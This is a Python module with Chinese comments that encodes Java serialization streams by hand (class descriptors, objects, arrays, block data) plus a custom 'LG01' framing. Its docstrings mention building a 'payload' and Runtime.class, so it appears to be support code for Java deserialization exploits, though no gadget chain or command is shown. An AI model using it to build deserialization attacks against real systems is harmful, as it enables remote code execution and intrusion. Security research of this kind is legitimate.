# -*- coding: utf-8 -*-
"""jser.py -- 从零构造 Java 序列化字节流的最小编码器。

只实现本项目 payload 所需的 Java Object Serialization Stream Protocol
子集（对象/类描述符/字符串/数组/类/块数据）。刻意不写回引用：每个类
描述符、字符串、数组都完整重写，反序列化端完全接受重复描述符，因此
不需要维护句柄表，字节布局可以逐段推演。
"""

import struct

MAGIC = b"\xac\xed\x00\x05"

TC_NULL = 0x70
TC_REFERENCE = 0x71
TC_CLASSDESC = 0x72
TC_OBJECT = 0x73
TC_STRING = 0x74
TC_ARRAY = 0x75
TC_CLASS = 0x76
TC_BLOCKDATA = 0x77
TC_ENDBLOCKDATA = 0x78

SC_WRITE_METHOD = 0x01
SC_SERIALIZABLE = 0x02


def u16(n):
    return struct.pack(">H", n)


def i32(n):
    return struct.pack(">i", n)


def u32(n):
    return struct.pack(">I", n)


def i64(n):
    return struct.pack(">q", n)


def f32(n):
    return struct.pack(">f", n)


def utf(s):
    b = s.encode("utf-8")
    return u16(len(b)) + b


def string(s):
    """TC_STRING"""
    return bytes([TC_STRING]) + utf(s)


def null():
    return bytes([TC_NULL])


def blockdata(b):
    if len(b) > 255:
        raise ValueError("blockdata too long")
    return bytes([TC_BLOCKDATA, len(b)]) + b


def classdesc(name, suid, flags, fields, superdesc=b"\x70"):
    """类描述符。fields: [(typecode, field_name, type_string_or_None)]"""
    out = bytearray()
    out += bytes([TC_CLASSDESC]) + utf(name) + i64(suid)
    out += bytes([flags]) + u16(len(fields))
    for tc, fname, tstr in fields:
        out += tc.encode("ascii") + utf(fname)
        if tc in ("L", "["):
            out += string(tstr)
    out += bytes([TC_ENDBLOCKDATA])
    out += superdesc
    return bytes(out)


def obj(name, suid, flags, fields, values, custom=b"", superdesc=b"\x70"):
    """普通对象。values 为各字段的已编码字节；flags 含 SC_WRITE_METHOD 时
    追加 custom 数据并以 ENDBLOCKDATA 收尾（对应 writeObject 的块）。"""
    out = bytearray()
    out += bytes([TC_OBJECT]) + classdesc(name, suid, flags, fields, superdesc)
    for v in values:
        out += v
    if flags & SC_WRITE_METHOD:
        out += custom
        out += bytes([TC_ENDBLOCKDATA])
    return bytes(out)


def obj_array(tname, suid, elems):
    """对象数组：类描述符 + 4 字节元素个数 + 各元素编码字节。"""
    out = bytearray()
    out += bytes([TC_ARRAY]) + classdesc(tname, suid, SC_SERIALIZABLE, [], b"\x70")
    out += u32(len(elems))
    for e in elems:
        out += e
    return bytes(out)


def byte_array(data):
    """[B 数组：4 字节长度 + 原始字节。"""
    out = bytearray()
    out += bytes([TC_ARRAY]) + classdesc("[B", -5984413125824719648, SC_SERIALIZABLE, [], b"\x70")
    out += i32(len(data)) + data
    return bytes(out)


def clazz(name, suid, flags=0, fields=(), superdesc=b"\x70"):
    """TC_CLASS：把某个类本身作为对象值（例如 Runtime.class）。"""
    return bytes([TC_CLASS]) + classdesc(name, suid, flags, fields, superdesc)


def frame(payload):
    """LG01 分帧：魔数 + 版本 + 大端长度 + 负载。"""
    return b"LG01" + b"\x01" + struct.pack(">I", len(payload)) + payload
